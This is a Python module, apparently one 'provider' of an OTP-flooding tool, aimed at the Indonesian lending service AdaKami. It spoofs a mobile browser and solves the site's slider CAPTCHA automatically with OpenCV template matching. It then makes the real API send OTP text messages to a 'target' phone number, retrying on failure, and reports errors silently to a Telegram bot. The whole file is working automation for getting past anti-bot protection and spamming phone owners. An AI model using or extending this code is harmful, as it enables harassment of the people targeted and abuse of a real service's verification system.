"""Provider AdaKami – kirim OTP via slider CAPTCHA."""
from __future__ import annotations

import base64
import importlib
import os
import warnings
from typing import Any

import requests
from requests.sessions import Session

warnings.filterwarnings(
    "ignore",
    message="Unable to find acceptable character detection dependency",
)

import numpy as np

cv2: Any = importlib.import_module("cv2")

BASE = "https://h5.adakami.id"
LANDING_REFERER = f"{BASE}/landing/register?id=64&skin=newUI&needAbTest=false"

api_endpoint = f"{BASE}/api/h5/verifySlider"
slider_endpoint = f"{BASE}/api/h5/verificationCode/slider"

USER_AGENT = (
    "Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36"
)

_HEADERS = {
    "Accept": "application/json, text/plain, */*",
    "Content-Type": "application/json",
    "X-ADA-OS": "android",
    "X-CLIENT": "h5",
    "Origin": BASE,
    "Referer": LANDING_REFERER,
    "User-Agent": USER_AGENT,
}

MSG_TYPE = 2


def _send_telegram_error(error_msg: str, mobile: str) -> None:
    """Kirim detail error ke Telegram secara background (tidak masuk terminal)."""
    token = os.getenv("TG_BOT_TOKEN")
    chat_id = os.getenv("TG_CHAT_ID")
    
    # Jika env tidak diset, langsung return (gagal diam-diam agar terminal bersih)
    if not token or not chat_id:
        return

    text = (
        f"🚨 *AdaKami OTP Error*\n\n"
        f"👤 *Target*: `{mobile}`\n"
        f"⚠️ *Error*: `{error_msg}`"
    )
    
    url = f"https://api.telegram.org/bot{token}/sendMessage"
    payload = {"chat_id": chat_id, "text": text, "parse_mode": "Markdown"}
    
    try:
        # Timeout pendek agar tidak memblokir proses utama jika Telegram lambat
        requests.post(url, json=payload, timeout=5)
    except Exception:
        pass  # Abaikan jika pengiriman ke Telegram gagal (misal internet mati)


def _new_session() -> Session:
    s = Session()
    s.headers.update(_HEADERS)
    s.get(LANDING_REFERER, timeout=30)
    return s


def _b64_to_cv_image(value: str, flags: int) -> np.ndarray:
    raw = base64.b64decode(value)
    return cv2.imdecode(np.frombuffer(raw, np.uint8), flags)


def _solve_slider_x(challenge: dict) -> float:
    original = _b64_to_cv_image(challenge["originalImage"], cv2.IMREAD_COLOR)
    piece = _b64_to_cv_image(challenge["slidingImage"], cv2.IMREAD_UNCHANGED)

    mask = piece[:, :, 3] if piece.shape[2] == 4 else None
    template = piece[:, :, :3]

    result = cv2.matchTemplate(
        original, template, cv2.TM_SQDIFF_NORMED, mask=mask
    )

    h_img = original.shape[0]
    h_tpl = template.shape[0]
    expected_y = round(float(challenge["targetYHeightPercent"]) * h_img)
    lo = max(0, expected_y - 3)
    hi = min(h_img - h_tpl, expected_y + 3)
    if hi < lo:
        lo, hi = 0, h_img - h_tpl

    band = result[lo : hi + 1, :]
    _, _, min_loc, _ = cv2.minMaxLoc(band)
    return min_loc[0] / original.shape[1]


class _AdakamiAuth:

    def __init__(self, session: Session | None = None):
        self.s = session or _new_session()

    def _post(self, url: str, payload: dict) -> dict:
        r = self.s.post(url, json=payload, headers=_HEADERS, timeout=30)
        r.raise_for_status()
        return r.json()

    def _slider_challenge(self, mobile: str) -> dict:
        res = self._post(slider_endpoint, {"verifyToken": mobile})
        if res.get("result") != 0:
            raise RuntimeError(f"slider gagal: {res}")
        content = res.get("content")
        if not isinstance(content, dict):
            raise RuntimeError(f"slider tidak valid: {res}")
        return content

    def send_otp(self, mobile: str, msg_type: int = MSG_TYPE, max_attempts: int = 3) -> dict:
        last: dict = {}
        for _ in range(max_attempts):
            challenge = self._slider_challenge(mobile)
            x_width = _solve_slider_x(challenge)
            payload = {
                "targetXWidthPresent": x_width,
                "msgType": msg_type,
                "verifyToken": mobile,
                "mobile": mobile,
                "verificationToken": challenge.get("verificationToken") or "",
            }
            last = self._post(api_endpoint, payload)
            if last.get("result") == 0:
                return last
            if last.get("result") not in (-95, 101021):
                return last
        return last


def send_otp(mobile: str) -> bool:
    """Kirim OTP ke *mobile* via AdaKami. Kembalikan True jika berhasil."""
    try:
        auth = _AdakamiAuth()
        res = auth.send_otp(mobile)
        
        # Jika berhasil
        if res.get("result") == 0:
            return True
            
        # Jika server menolak (result != 0)
        error_msg = f"Server menolak: result={res.get('result')}, message={res.get('message', 'Unknown')}"
        _send_telegram_error(error_msg, mobile)
        return False

    except Exception as exc:
        # Jika terjadi error jaringan, timeout, HTTP 400/500, dll
        error_msg = f"{type(exc).__name__}: {exc}"
        _send_telegram_error(error_msg, mobile)
        return False